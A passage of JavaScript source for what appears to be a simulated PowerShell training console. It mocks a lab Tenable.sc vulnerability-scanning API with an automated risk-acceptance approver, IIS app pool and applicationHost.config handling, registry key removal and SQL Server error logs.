    if (/^https?:\/\/lab-acas(\.lab\.local)?(:\d+)?\/?$/i.test(uri) || !/^\/rest(\/|$)/i.test(path)) return { status: 200, html: true, text: '<!DOCTYPE html><html><head><title>Tenable.sc (lab)</title></head><body><p>Lab Tenable.sc web console. Sign in with your account (in a real browser). The REST API is at https://lab-acas/rest/.</p></body></html>' };
    if (/^http:/i.test(uri)) throw new PSError(cmdName + ' : Unable to connect to the remote server. (Tenable.sc answers on https only.)');
    var headers = b.get('Headers'), key = null;
    if (headers && headers.__hash) Object.keys(headers.__data).forEach(function (k) { if (k === 'x-apikey') key = headers.__data[k]; });
    if (key && key.__type === 'SecureString') throw new PSError(cmdName + ' : The remote server returned an error: (403) Forbidden. (The header held a SecureString object, not the key text. Use Get-Secret -AsPlainText just before the call.)');
    var ks = toStr(key || '').replace(/\s+/g, '').toLowerCase();
    if (ks !== 'accesskey=lab-access-not-real;secretkey=lab-secret-not-real') throw new PSError(cmdName + ' : The remote server returned an error: (403) Forbidden.' + (key ? ' (The API keys are wrong.)' : ' (Tenable.sc wants your API keys in an x-apikey header. They are in the vault as LabAcasApiKey.)'));
    var A = this.acas(), lp = path.toLowerCase().replace(/^\/rest/, '');
    this.issmReview(A);
    function body() {
      var raw = b.get('Body');
      if (raw === undefined) throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (Send the request as JSON with -Body and -ContentType \'application/json\'.)');
      if (raw && (raw.__hash || raw.__type === 'PSCustomObject')) throw new PSError(cmdName + " : The remote server returned an error: (400) Bad Request. (The body is a hashtable. Turn it into JSON first: $body | ConvertTo-Json -Depth 6)");
      try { return JSON.parse(toStr(raw)); } catch (ex) { throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (The body is not valid JSON. Build it with ConvertTo-Json -Depth 6.)'); }
    }
    function list(items) { var f = q.fields; var u = items.map(function (o) { return pick(o, f); }); return wrap({ usable: u, manageable: u }); }
    function one(items, id) { var o = items.filter(function (x) { return x.id === id; })[0]; if (!o) throw new PSError(cmdName + ' : The remote server returned an error: (403) Forbidden. (No object with ID ' + id + ', or your role cannot see it.)'); return wrap(q.fields ? pick(o, q.fields) : o); }
    var mm;
    if (lp === '/currentuser') return { status: 200, body: wrap({ id: '5', username: 'lab.test', firstname: 'Lab', lastname: 'Test', role: { id: '3', name: 'Security Analyst' }, group: { id: '2', name: 'Lab Servers' }, lastLogin: String(epoch(new Date())) }) };
    if (lp === '/repository') return { status: 200, body: wrap([{ id: '1', name: 'Lab-Repo', description: 'IPv4 repository for the lab servers', type: 'Local', dataFormat: 'IPv4' }]) };
    if (lp === '/asset' && method === 'GET') return { status: 200, body: list(A.assets) };
    if (lp === '/asset' && method === 'POST') {
      var ab = body(); if (!ab.name) throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (An asset list needs a name.)');
      var na = { id: String(A.nextAsset++), name: ab.name, description: ab.description || '', type: ab.type || 'static' };
      if (na.type === 'dnsname') na.definedDNSNames = toStr(ab.definedDNSNames || ''); else na.definedIPs = toStr(ab.definedIPs || '');
      A.assets.push(na); return { status: 200, body: wrap(na) };
    }
    if ((mm = /^\/asset\/(\d+)$/.exec(lp))) {
      if (method === 'PATCH') { var pa = A.assets.filter(function (x) { return x.id === mm[1]; })[0]; if (!pa) return one(A.assets, mm[1]); var pb = body(); ['name', 'description', 'definedIPs', 'definedDNSNames'].forEach(function (k) { if (pb[k] !== undefined) pa[k] = toStr(pb[k]); }); return { status: 200, body: wrap(pa) }; }
      return { status: 200, body: one(A.assets, mm[1]) };
    }
    if (lp === '/policy') return { status: 200, body: list(A.policies) };
    if ((mm = /^\/policy\/(\d+)$/.exec(lp))) return { status: 200, body: one(A.policies, mm[1]) };
    if (lp === '/credential') return { status: 200, body: list(A.credentials) };
    if ((mm = /^\/credential\/(\d+)$/.exec(lp))) return { status: 200, body: one(A.credentials, mm[1]) };
    function named(items, ref) { var o = items.filter(function (x) { return x.id === ref.id; })[0]; return { id: ref.id, name: o ? o.name : '', description: o ? (o.description || '') : '' }; }
    function expandScan(sc) { var c = {}; for (var k in sc) c[k] = sc[k]; c.policy = named(A.policies, sc.policy); c.assets = sc.assets.map(function (x) { return named(A.assets, x); }); c.credentials = sc.credentials.map(function (x) { return named(A.credentials, x); }); return c; }
    if (lp === '/scan' && method === 'GET') return { status: 200, body: list(A.scans.map(expandScan)) };
    if (lp === '/scan' && method === 'POST') {
      var sb = body(); if (!sb.name || !sb.policy) throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (A scan needs at least a name, a policy and targets: assets or ipList.)');
      var ns = { id: String(A.nextScan++), name: sb.name, description: sb.description || '', policy: { id: toStr(sb.policy.id) }, assets: (sb.assets || []).map(function (x) { return { id: toStr(x.id) }; }), ipList: toStr(sb.ipList || ''), credentials: (sb.credentials || []).map(function (x) { return { id: toStr(x.id) }; }), schedule: sb.schedule || { type: 'template' } };
      if (!A.policies.some(function (p) { return p.id === ns.policy.id; })) throw new PSError(cmdName + ' : The remote server returned an error: (403) Forbidden. (No policy with ID ' + ns.policy.id + '.)');
      A.scans.push(ns); return { status: 200, body: wrap(ns) };
    }
    if ((mm = /^\/scan\/(\d+)\/launch$/.exec(lp)) && method === 'POST') {
      var sc = A.scans.filter(function (x) { return x.id === mm[1]; })[0]; if (!sc) return one(A.scans, mm[1]);
      var ips = [], names = [];
      sc.assets.forEach(function (a) { var as = A.assets.filter(function (x) { return x.id === a.id; })[0]; if (!as) return; if (as.definedIPs) ips = ips.concat(as.definedIPs.split(',')); if (as.definedDNSNames) names = names.concat(as.definedDNSNames.split(',')); });
      if (sc.ipList) sc.ipList.split(',').forEach(function (x) { x = x.trim(); if (/^\d+\.\d+\.\d+\.\d+$/.test(x)) ips.push(x); else names.push(x); });
      var hosts = [], seen = {};
      ips.forEach(function (ip) { var h = hostOfIp(ip.trim()); if (h && !seen[h]) { seen[h] = 1; hosts.push(h); } });
      names.forEach(function (n) { var h = hostOfName(n.trim()); if (h && !seen[h]) { seen[h] = 1; hosts.push(h); } });
      var audit = sc.policy.id === '23', disc = sc.policy.id === '22', now = new Date(), f = [];
      if (!disc) hosts.forEach(function (h) { f = f.concat(self.acasFindings(h, audit, now)); });
      if (disc) hosts.forEach(function (h) { f.push({ host: h, ip: ACAS_IP[h], pluginID: '19506', port: '0', protocol: 'TCP', pluginText: 'Scan policy used : Lab - Host Discovery\nCredentialed checks : no' }); });
      var nr = { id: String(A.nextResult++), name: sc.name, scanID: sc.id, status: 'Completed', startTime: epoch(now), finishTime: epoch(now) + (audit ? 900 : 600), totalIPs: ips.length + names.length, scannedIPs: hosts.length, findings: f, hosts: hosts };
      A.results.push(nr);
      return { status: 200, body: wrap({ scanID: sc.id, scanResult: { id: nr.id, name: nr.name, status: 'Queued', initiatorID: '5', ownerID: '5', startTime: String(nr.startTime), finishTime: '-1', importStatus: 'No Results' } }) };
    }
    if ((mm = /^\/scan\/(\d+)$/.exec(lp))) {
      if (method === 'PATCH') { var ps = A.scans.filter(function (x) { return x.id === mm[1]; })[0]; if (!ps) return one(A.scans, mm[1]); var psb = body(); ['name', 'description', 'ipList', 'schedule'].forEach(function (k) { if (psb[k] !== undefined) ps[k] = psb[k]; }); if (psb.assets) ps.assets = psb.assets.map(function (x) { return { id: toStr(x.id) }; }); if (psb.policy) ps.policy = { id: toStr(psb.policy.id) }; return { status: 200, body: wrap(ps) }; }
      if (method === 'DELETE') { A.scans = A.scans.filter(function (x) { return x.id !== mm[1]; }); return { status: 200, body: wrap([]) }; }
      return { status: 200, body: one(A.scans.map(expandScan), mm[1]) };
    }
    if (lp === '/scanresult') {
      var rs = A.results.slice().sort(function (a, c) { return c.startTime - a.startTime; }).map(resultPublic);
      var f2 = q.fields; var u2 = rs.map(function (o) { return f2 ? pick(o, f2) : { id: o.id, name: o.name, description: '', status: o.status }; });
      return { status: 200, body: wrap({ usable: u2, manageable: u2 }) };
    }
    if ((mm = /^\/scanresult\/(\d+)$/.exec(lp))) { var rr = A.results.filter(function (x) { return x.id === mm[1]; })[0]; if (!rr) return one([], mm[1]); var pub = resultPublic(rr); return { status: 200, body: wrap(q.fields ? pick(pub, q.fields) : pub) }; }
    if ((mm = /^\/plugin\/(\d+)$/.exec(lp))) { var pl = AC_PLUGINS[mm[1]]; if (!pl) return one([], mm[1]); return { status: 200, body: wrap({ id: mm[1], name: pl.name, family: { name: pl.family }, synopsis: pl.synopsis, solution: pl.solution, riskFactor: AC_SEV[pl.sev], cvssV3BaseScore: pl.cvss || '', vprScore: pl.vpr || '', exploitAvailable: pl.exploit || 'No', xrefs: pl.xref || '', cve: pl.cve || '' }) }; }
    if (lp === '/analysis' && method === 'POST') {
      var qb = body(), qq = qb.query || {}, tool = toStr(qq.tool || 'vulndetails').toLowerCase(), srcType = toStr(qb.sourceType || 'cumulative').toLowerCase();
      if (toStr(qb.type || qq.type) !== 'vuln') throw new PSError(cmdName + " : The remote server returned an error: (400) Bad Request. (This lab answers analysis of type 'vuln'.)");
      var rows = this.acasRows(srcType, qb.scanID || qq.scanID);
      if (!rows) throw new PSError(cmdName + ' : The remote server returned an error: (403) Forbidden. (No scan result with ID ' + (qb.scanID || qq.scanID) + '.)');
      try { rows = filterRows(rows, qq.filters, A); } catch (fe) { throw new PSError(cmdName + " : The remote server returned an error: (400) Bad Request. (This lab doesn't know the filter '" + String(fe.message).replace(/^filter:/, '') + "'. Try severity, pluginID, ip, dnsName, pluginName, pluginText, family, xref, cve, exploitAvailable, firstSeen, lastSeen or acceptRiskStatus.)"); }
      var res;
      if (tool === 'vulndetails' || tool === 'listvuln') res = rows.sort(function (a, c) { return Number(c.severity.id) - Number(a.severity.id) || Number(a.pluginID) - Number(c.pluginID) || (a.ip < c.ip ? -1 : 1); }).map(function (r) { var o = stripRow(r); if (tool === 'listvuln') { delete o.pluginText; delete o.synopsis; delete o.solution; } return o; });
      else if (tool === 'sumid') {
        var by = {}; rows.forEach(function (r) { var k = r.pluginID + '|' + r.pluginName; (by[k] = by[k] || { pluginID: r.pluginID, name: r.pluginName, severity: r.severity, family: r.family, vprScore: r.vprScore, hosts: {} }).hosts[r.ip] = 1; });
        res = Object.keys(by).map(function (k) { var x = by[k]; var n = Object.keys(x.hosts).length; return { pluginID: x.pluginID, name: x.name, severity: x.severity, family: x.family, vprScore: x.vprScore, total: String(n), hostTotal: String(n) }; })
          .sort(function (a, c) { return Number(c.severity.id) - Number(a.severity.id) || Number(c.hostTotal) - Number(a.hostTotal) || Number(a.pluginID) - Number(c.pluginID); });
      } else if (tool === 'sumip') {
        var bi = {}; rows.forEach(function (r) { var x = bi[r.ip] = bi[r.ip] || { ip: r.ip, dnsName: r.dnsName, netbiosName: r.netbiosName, c: [0, 0, 0, 0, 0], lastSeen: 0 }; x.c[Number(r.severity.id)]++; x.lastSeen = Math.max(x.lastSeen, Number(r.lastSeen)); });
        res = Object.keys(bi).sort().map(function (k) { var x = bi[k]; return { ip: x.ip, dnsName: x.dnsName, netbiosName: x.netbiosName, score: String(x.c[4] * 40 + x.c[3] * 10 + x.c[2] * 3 + x.c[1]), total: String(x.c.reduce(function (a, c) { return a + c; }, 0)), severityCritical: String(x.c[4]), severityHigh: String(x.c[3]), severityMedium: String(x.c[2]), severityLow: String(x.c[1]), severityInfo: String(x.c[0]), lastSeen: String(x.lastSeen) }; });
      } else throw new PSError(cmdName + " : The remote server returned an error: (400) Bad Request. (This lab answers the tools vulndetails, listvuln, sumid and sumip.)");
      var so = Number(qb.startOffset || qq.startOffset || 0), eo = Number(qb.endOffset || qq.endOffset || 50), all = res.length;
      res = res.slice(so, eo);
      return { status: 200, body: wrap({ totalRecords: String(all), returnedRecords: res.length, startOffset: String(so), endOffset: String(eo), results: res }) };
    }
    if (lp === '/acceptriskrule' || lp === '/recastriskrule') {
      var isAcc = lp === '/acceptriskrule', store = isAcc ? A.accept : A.recast;
      if (method === 'GET') return { status: 200, body: wrap(store) };
      if (method === 'POST' && isAcc) throw new PSError(cmdName + ' : The remote server returned an error: (403) Forbidden. (Only the ISSM approves a risk acceptance and creates accept risk rules, even though your role has the permission. Send the ISSM the request instead: Day 13.)');
      if (method === 'POST') {
        var rb = body();
        if (!rb.plugin || !rb.plugin.id) throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (A rule needs plugin = @{ id = ... }.)');
        if (!rb.comments) throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (Write the reason and the evidence in comments: the rule is useless without it.)');
        if (!isAcc && (!rb.newSeverity || rb.newSeverity.id === undefined)) throw new PSError(cmdName + ' : The remote server returned an error: (400) Bad Request. (A recast rule needs newSeverity = @{ id = ... }.)');
        var rule = { id: String(A.nextRule++), plugin: { id: toStr(rb.plugin.id) }, hostType: toStr(rb.hostType || 'ip'), hostValue: toStr(rb.hostValue || ''), port: rb.port !== undefined ? toStr(rb.port) : '', protocol: rb.protocol !== undefined ? toStr(rb.protocol) : '', comments: toStr(rb.comments), expires: toStr(rb.expires !== undefined ? rb.expires : '-1'), createdTime: String(epoch(new Date())), user: { username: 'lab.test' } };
        if (!isAcc) rule.newSeverity = { id: toStr(rb.newSeverity.id) };
        if (rule.hostType === 'dnsname') { var hh = hostOfName(rule.hostValue); if (hh) rule.hostValue = ACAS_IP[hh]; }
        store.push(rule); return { status: 200, body: wrap(rule) };
      }
    }
    throw new PSError(cmdName + ' : The remote server returned an error: (404) Not Found.');
  };
  // The lab's ISSM: approves each risk acceptance request saved in C:\Lab\ACAS\Requests
  // and creates the accept risk rule as lab.issm. (At work, the ISSM decides in their own time.)
  Session.prototype.issmReview = function (A) {
    var fs = this.fs, pre = 'c:\\lab\\acas\\requests\\';
    A.reviewed = A.reviewed || {};
    Object.keys(fs).forEach(function (k) {
      if (k.indexOf(pre) !== 0 || !/\.txt$/.test(k) || A.reviewed[k] || fs[k].type !== 'file') return;
      A.reviewed[k] = true;
      var t = toStr(fs[k].content || ''), m;
      var ip = (m = /\((\d+\.\d+\.\d+\.\d+)\), port (\S+)/.exec(t)) ? m : null, plug = /^Finding:\s+(\d+)/m.exec(t);
      if (!ip || !plug) return;
      var tk = /\(ticket ([^)]+)\)/.exec(t), why = /^Reason:\s+(.*)$/m.exec(t), until = /^Until:\s+(\d{4})-(\d{2})-(\d{2})/m.exec(t);
      var exp = until ? String(epoch(new Date(+until[1], +until[2] - 1, +until[3], 23, 59, 59))) : String(epoch(new Date()) + 30 * 86400);
      A.accept.push({ id: String(A.nextRule++), plugin: { id: plug[1] }, hostType: 'ip', hostValue: ip[1], port: ip[2].replace(/,$/, ''), protocol: '6',
        comments: 'Approved by the ISSM. Ticket ' + (tk ? tk[1] : '?') + '. ' + (why ? why[1].trim() : ''), expires: exp, createdTime: String(epoch(new Date())), user: { username: 'lab.issm' } });
    });
  };
  var _apiCallAC = Session.prototype.apiCall;
  Session.prototype.apiCall = function (b, cmdName) {
    if (/^https?:\/\/lab-acas(\.lab\.local)?([:\/?]|$)/i.test(toStr(b.get('Uri', 0)))) return this.acasCall(b, cmdName);
    return _apiCallAC.call(this, b, cmdName);
  };
  var _siteLikeAC = siteLike;
  siteLike = function (uri) { return /^https?:\/\/lab-acas(\.lab\.local)?([:\/?]|$)/i.test(uri) || _siteLikeAC(uri); };

  // ---- Remove-Item on a registry key ----
  var _removeItemAC = COMMANDS['remove-item'].impl;
  COMMANDS['remove-item'].impl = function (b, input, ctx) {
    var p = b.get('Path', 0); if (p === undefined) p = b.get('LiteralPath');
    if (p === undefined || !toArr(p).every(function (x) { return /^(hklm|hkcu):/i.test(toStr(x)); })) return _removeItemAC.call(this, b, input, ctx);
    var self = this, reg = this.registry();
    toArr(p).forEach(function (pp) {
      var k = self.regGet(pp);
      if (!k) { self.nonTerm("Remove-Item : Cannot find path '" + regKey(pp) + "' because it does not exist.", ctxFor(b)); return; }
      var low = k.path.toLowerCase(), subs = Object.keys(reg).filter(function (x) { return x.indexOf(low + '\\') === 0; });
      if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Remove Key" on target "Item: ' + k.path.replace(/^HKLM:/, 'HKEY_LOCAL_MACHINE').replace(/^HKCU:/, 'HKEY_CURRENT_USER') + '".'); return; }
      if (subs.length && !b.sw('Recurse')) { self.nonTerm('Remove-Item : The key ' + k.path + ' has subkeys and the Recurse parameter was not specified.', ctxFor(b)); return; }
      delete reg[low]; subs.forEach(function (x) { delete reg[x]; });
    });
    return [];
  };

  // ---- more DateTimeOffset: [DateTimeOffset]::Now.AddDays(30).ToUnixTimeSeconds(), and casts ----
  function mkDto(d) { return { __type: 'DateTimeOffset', DateTime: d, LocalDateTime: d, UtcDateTime: d, Date: new Date(d.getFullYear(), d.getMonth(), d.getDate()) }; }
  function shiftDate(d, unit, n) {
    var r = new Date(d.getTime()); n = Number(n);
    if (unit === 'days') r.setDate(r.getDate() + n); else if (unit === 'hours') r.setTime(r.getTime() + n * 3600000); else if (unit === 'minutes') r.setTime(r.getTime() + n * 60000);
    else if (unit === 'seconds') r.setTime(r.getTime() + n * 1000); else if (unit === 'months') r.setMonth(r.getMonth() + n); else if (unit === 'years') r.setFullYear(r.getFullYear() + n);
    return r;
  }
  var _staticMemberAC2 = Session.prototype.staticMember;
  Session.prototype.staticMember = function (type, name) {
    var t = type.toLowerCase().replace(/^system\./, ''), m = /^(now|utcnow|today)\.add(days|hours|minutes|seconds|months|years)$/i.exec(name);
    if ((t === 'datetimeoffset' || t === 'datetime') && m) {
      return { __type: 'StaticMethod', fn: function (x) { var base = new Date(); if (m[1].toLowerCase() === 'today') base.setHours(0, 0, 0, 0); var d = shiftDate(base, m[2].toLowerCase(), x); return t === 'datetime' ? d : mkDto(d); } };
    }
    return _staticMemberAC2.call(this, type, name);
  };
  var _callMethodAC2 = Session.prototype.callMethod;
  Session.prototype.callMethod = function (e) {
    var nm = toStr(e.name).toLowerCase(), m = /^add(days|hours|minutes|seconds|months|years)$/.exec(nm);
    if (m || nm === 'tounixtimeseconds') {
      var o = this.evalExpr(e.o), self = this;
      if (o && o.__type === 'DateTimeOffset') {
        if (nm === 'tounixtimeseconds') return Math.floor(o.DateTime.getTime() / 1000);
        return mkDto(shiftDate(o.DateTime, m[1], self.evalExpr(e.args[0])));
      }
    }
    return _callMethodAC2.call(this, e);
  };
  var _castAC = Session.prototype.cast;
  Session.prototype.cast = function (type, v) {
    var t = type.toLowerCase().replace(/^system\./, '');
    if (t === 'datetimeoffset') { if (v && v.__type === 'DateTimeOffset') return v; return mkDto(isDate(v) ? v : _castAC.call(this, 'datetime', v)); }
    return _castAC.call(this, type, v);
  };

  // =====================================================================
  //  IIS administration course: app pool settings under IIS:\AppPools,
  //  and applicationHost.config with its configuration history.
  // =====================================================================
  function iaPoolCfg(p) {
    if (!p.cfg) p.cfg = { autoStart: true, queueLength: 1000,
      processModel: { identityType: 'ApplicationPoolIdentity', userName: '', idleTimeout: '00:20:00', maxProcesses: 1 },
      recycling: { periodicRestart: { time: '1.05:00:00', requests: 0, privateMemory: 0, schedule: [] } },
      failure: { rapidFailProtection: true, rapidFailProtectionInterval: '00:05:00', rapidFailProtectionMaxCrashes: 5 } };
    return p.cfg;
  }
  function iaPoolObj(p) {
    var c = iaPoolCfg(p);
    function o(x) { var r = { __type: 'PSCustomObject' }; for (var k in x) r[k] = x[k]; return r; }
    return o({ name: p.Name, state: p.State, managedRuntimeVersion: p.ManagedRuntimeVersion, managedPipelineMode: p.ManagedPipelineMode, startMode: p.StartMode, autoStart: c.autoStart, queueLength: c.queueLength,
      processModel: o(c.processModel), recycling: o({ periodicRestart: o({ time: c.recycling.periodicRestart.time, requests: c.recycling.periodicRestart.requests, privateMemory: c.recycling.periodicRestart.privateMemory,
        schedule: o({ Collection: c.recycling.periodicRestart.schedule.map(function (v) { return o({ value: v }); }) }) }) }), failure: o(c.failure) });
  }
  function iaPoolPath(p, path) {
    var parts = path.split('.'), obj = iaPoolObj(p);
    for (var i = 0; i < parts.length; i++) {
      var k = Object.keys(obj).filter(function (x) { return x.toLowerCase() === parts[i].toLowerCase(); })[0];
      if (k === undefined) return undefined; obj = obj[k];
    }
    return obj;
  }
  var _setItemPropertyIA = COMMANDS['set-itemproperty'].impl;
  COMMANDS['set-itemproperty'].impl = function (b, input, ctx) {
    var p = toStr(b.get('Path', 0)), m = /^iis:\\apppools\\(.+)$/i.exec(p.replace(/\//g, '\\'));
    if (!m) return _setItemPropertyIA.call(this, b, input, ctx);
    var st = iisOf(this, 'Set-ItemProperty'), pool = findPool(st, m[1]);
    if (!pool) throw new PSError("Set-ItemProperty : Cannot find path 'IIS:\\AppPools\\" + m[1] + "' because it does not exist.");
    var n = toStr(b.get('Name', 1)).toLowerCase(), raw = b.get('Value', 2), c = iaPoolCfg(pool);
    var v = raw && raw.__hash ? raw : toStr(raw);
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Set-ItemProperty" on target "IIS:\\AppPools\\' + pool.Name + '" (' + b.get('Name', 1) + ').'); return []; }
    var ts = /^(\d+\.)?\d{1,2}:\d{2}:\d{2}$/;
    function needTs(x) { if (!ts.test(x)) throw new PSError("Set-ItemProperty : '" + x + "' is not a valid value for " + b.get('Name', 1) + ". Use a time span like 00:20:00, or 00:00:00 to turn it off."); return x.replace(/^(\d):/, '0$1:'); }
    if (n === 'startmode') { if (!/^(ondemand|alwaysrunning)$/i.test(v)) throw new PSError("Set-ItemProperty : startMode must be OnDemand or AlwaysRunning."); pool.StartMode = /^a/i.test(v) ? 'AlwaysRunning' : 'OnDemand'; }
    else if (n === 'autostart') c.autoStart = /^(true|1)$/i.test(v);
    else if (n === 'queuelength') c.queueLength = Number(v);
    else if (n === 'managedruntimeversion') pool.ManagedRuntimeVersion = v;
    else if (n === 'processmodel.idletimeout') c.processModel.idleTimeout = needTs(v);
    else if (n === 'processmodel.identitytype') { if (!/^(applicationpoolidentity|networkservice|localservice|localsystem|specificuser)$/i.test(v)) throw new PSError('Set-ItemProperty : identityType must be ApplicationPoolIdentity, NetworkService, LocalService, LocalSystem or SpecificUser.'); c.processModel.identityType = v; }
    else if (n === 'processmodel.maxprocesses') c.processModel.maxProcesses = Number(v);
    else if (n === 'recycling.periodicrestart.time') c.recycling.periodicRestart.time = needTs(v);
    else if (n === 'recycling.periodicrestart.privatememory') c.recycling.periodicRestart.privateMemory = Number(v);
    else if (n === 'recycling.periodicrestart.requests') c.recycling.periodicRestart.requests = Number(v);
    else if (n === 'recycling.periodicrestart.schedule') {
      var vals = toArr(raw).map(function (x) { return x && x.__hash ? toStr(x.__data['value']) : toStr(x); }).filter(function (x) { return x; });
      vals.forEach(needTs); c.recycling.periodicRestart.schedule = vals.map(function (x) { return x.replace(/^(\d):/, '0$1:'); });
    }
    else if (n === 'failure.rapidfailprotection') c.failure.rapidFailProtection = /^(true|1)$/i.test(v);
    else if (n === 'failure.rapidfailprotectionmaxcrashes') c.failure.rapidFailProtectionMaxCrashes = Number(v);
    else if (n === 'failure.rapidfailprotectioninterval') c.failure.rapidFailProtectionInterval = needTs(v);
    else throw new PSError("Set-ItemProperty : The practice console can set these on an app pool: startMode, autoStart, queueLength, managedRuntimeVersion, processModel.idleTimeout, processModel.identityType, processModel.maxProcesses, recycling.periodicRestart.time/requests/privateMemory/schedule, failure.rapidFailProtection/rapidFailProtectionMaxCrashes/rapidFailProtectionInterval.");
    return [];
  };
  var _getItemPropertyIA = COMMANDS['get-itemproperty'].impl;
  COMMANDS['get-itemproperty'].impl = function (b, input, ctx) {
    var p = toStr(b.get('Path', 0)), m = /^iis:\\apppools\\(.+)$/i.exec(p.replace(/\//g, '\\'));
    if (!m) return _getItemPropertyIA.call(this, b, input, ctx);
    var st = iisOf(this, 'Get-ItemProperty'), pool = findPool(st, m[1]);
    if (!pool) throw new PSError("Get-ItemProperty : Cannot find path 'IIS:\\AppPools\\" + m[1] + "' because it does not exist.");
    var n = b.get('Name', 1);
    if (n === undefined) return iaPoolObj(pool);
    var v = iaPoolPath(pool, toStr(n));
    if (v === undefined) throw new PSError('Get-ItemProperty : Property ' + toStr(n) + ' does not exist at path IIS:\\AppPools\\' + pool.Name + '.');
    return v;
  };
  // applicationHost.config, and older copies in the configuration history
  function appHostXml(h, withHttps, labMode) {
    var host = h.toLowerCase() + '.lab.local', thumb = h === 'LAB-WEB02' ? '2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E' : '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D';
    return ['<?xml version="1.0" encoding="UTF-8"?>', '<!-- Lab copy, trimmed for the course: a real applicationHost.config is much longer. -->', '<configuration>',
      '  <system.applicationHost>', '    <applicationPools>',
      '      <add name="DefaultAppPool" managedRuntimeVersion="v4.0" />',
      '      <add name="LabAppPool" managedRuntimeVersion="v4.0" startMode="' + (labMode || 'OnDemand') + '">', '        <processModel identityType="ApplicationPoolIdentity" idleTimeout="00:20:00" />', '      </add>',
      '      <applicationPoolDefaults managedRuntimeVersion="v4.0">', '        <processModel identityType="ApplicationPoolIdentity" />', '      </applicationPoolDefaults>', '    </applicationPools>',
      '    <sites>', '      <site name="Default Web Site" id="1">', '        <application path="/" applicationPool="DefaultAppPool">', '          <virtualDirectory path="/" physicalPath="%SystemDrive%\\inetpub\\wwwroot" />', '        </application>',
      '        <bindings>', '          <binding protocol="http" bindingInformation="*:80:" />', '        </bindings>', '      </site>',
      '      <site name="LabApp" id="2">', '        <application path="/" applicationPool="LabAppPool">', '          <virtualDirectory path="/" physicalPath="C:\\inetpub\\LabApp" />', '        </application>',
      '        <bindings>', '          <binding protocol="http" bindingInformation="*:8080:" />'].concat(withHttps ? ['          <binding protocol="https" bindingInformation="*:443:' + host + '" sslFlags="1" />'] : []).concat([
      '        </bindings>', '      </site>', '      <siteDefaults>', '        <logFile logFormat="W3C" directory="%SystemDrive%\\inetpub\\logs\\LogFiles" localTimeRollover="false" />', '      </siteDefaults>', '    </sites>',
      '  </system.applicationHost>', '  <system.webServer>', '    <directoryBrowse enabled="false" />', '    <httpErrors errorMode="DetailedLocalOnly" />',
      '    <httpProtocol>', '      <customHeaders>', '        <add name="X-Powered-By" value="ASP.NET" />', '      </customHeaders>', '    </httpProtocol>',
      '    <security>', '      <authentication>', '        <anonymousAuthentication enabled="true" userName="IUSR" />', '        <windowsAuthentication enabled="false" />', '        <basicAuthentication enabled="false" />', '      </authentication>', '      <requestFiltering>', '        <requestLimits maxAllowedContentLength="30000000" />', '      </requestFiltering>', '    </security>', '  </system.webServer>',
      '  <location path="LabApp/reports">', '    <system.webServer>', '      <directoryBrowse enabled="true" />', '    </system.webServer>', '  </location>',
      '</configuration>']).join('\r\n') + '\r\n';
  }
  var _makeFsIA = makeFs;
  makeFs = function () {
    var fs = _makeFsIA();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(400, 9) }; }
    function file(p, content, age) { var d = daysAgo(age === undefined ? 1 : age, 10); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d }; }
    [['C:', 'LAB-WEB01'], ['\\\\LAB-WEB02\\C$', 'LAB-WEB02']].forEach(function (x) {
      var root = x[0], h = x[1];
      ['\\Windows\\System32', '\\Windows\\System32\\inetsrv', '\\Windows\\System32\\inetsrv\\config', '\\inetpub\\history'].forEach(function (d) { dir(root + d, 30); });
      dir(root + '\\inetpub\\history\\CFGHISTORY_0000000007', 45); dir(root + '\\inetpub\\history\\CFGHISTORY_0000000008', 20);
      file(root + '\\Windows\\System32\\inetsrv\\config\\applicationHost.config', appHostXml(h, true), 20);
      file(root + '\\inetpub\\history\\CFGHISTORY_0000000008\\applicationHost.config', appHostXml(h, true), 20);
      file(root + '\\inetpub\\history\\CFGHISTORY_0000000007\\applicationHost.config', appHostXml(h, false), 45);
    });
    return fs;
  };

  // A request for a file that isn't in the site's folder gets 404 Not Found.
  var _siteResponseIA = siteResponse;
  siteResponse = function (session, cmdName, uri) {
    var r = _siteResponseIA(session, cmdName, uri);
    var m = /^https?:\/\/(lab-web0[12])(\.lab\.local)?(:(\d+))?(\/[^?#]*)?/i.exec(uri);
    if (r && r.status === 200 && m && m[5] && /\/[^\/]+\.[a-z0-9]+$/i.test(m[5])) {
      var h = m[1].toUpperCase(), port = m[4] || (/^https/i.test(uri) ? '443' : '80'), root = port === '80' ? '\\inetpub\\wwwroot' : '\\inetpub\\LabApp';
      var p = (h === COMPUTER ? 'C:' : '\\\\' + h + '\\C$') + root + decodeURIComponent(m[5]).replace(/\//g, '\\');
      if (!session.fs[p.toLowerCase()]) throw new PSError(cmdName + ' : The remote server returned an error: (404) Not Found.');
    }
    return r;
  };

  // =====================================================================
  //  SQL Server troubleshooting course: the error logs, file locations,
  //  logins and users, on LAB-SQL01 (now at 10.10.20.31).
  // =====================================================================
  var SQLROOT = 'C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL';
  function sqlLogEntries() {
    // [minutes ago, process, text] newest last, for ERRORLOG (current) and ERRORLOG.1 (previous)
    var boot = 35 * 1440 + 420, prev = boot + 95;
    var cur = [
      [boot, 'Server', 'Microsoft SQL Server 2022 (RTM-CU16) (KB5048033) - 16.0.4165.4 (X64)'],
      [boot, 'Server', 'UTC adjustment: -5:00'],
      [boot, 'Server', 'Logging SQL Server messages in file \'' + SQLROOT + '\\Log\\ERRORLOG\'.'],
      [boot, 'Server', 'The service account is \'LAB\\svc-sql\'. This is an informational message; no user action is required.'],
      [boot - 1, 'Server', 'Server is listening on [ \'any\' <ipv4> 1433].'],
      [boot - 1, 'spid9s', 'Clearing tempdb database.'],
      [boot - 1, 'Server', 'SQL Server is now ready for client connections. This is an informational message; no user action is required.'],
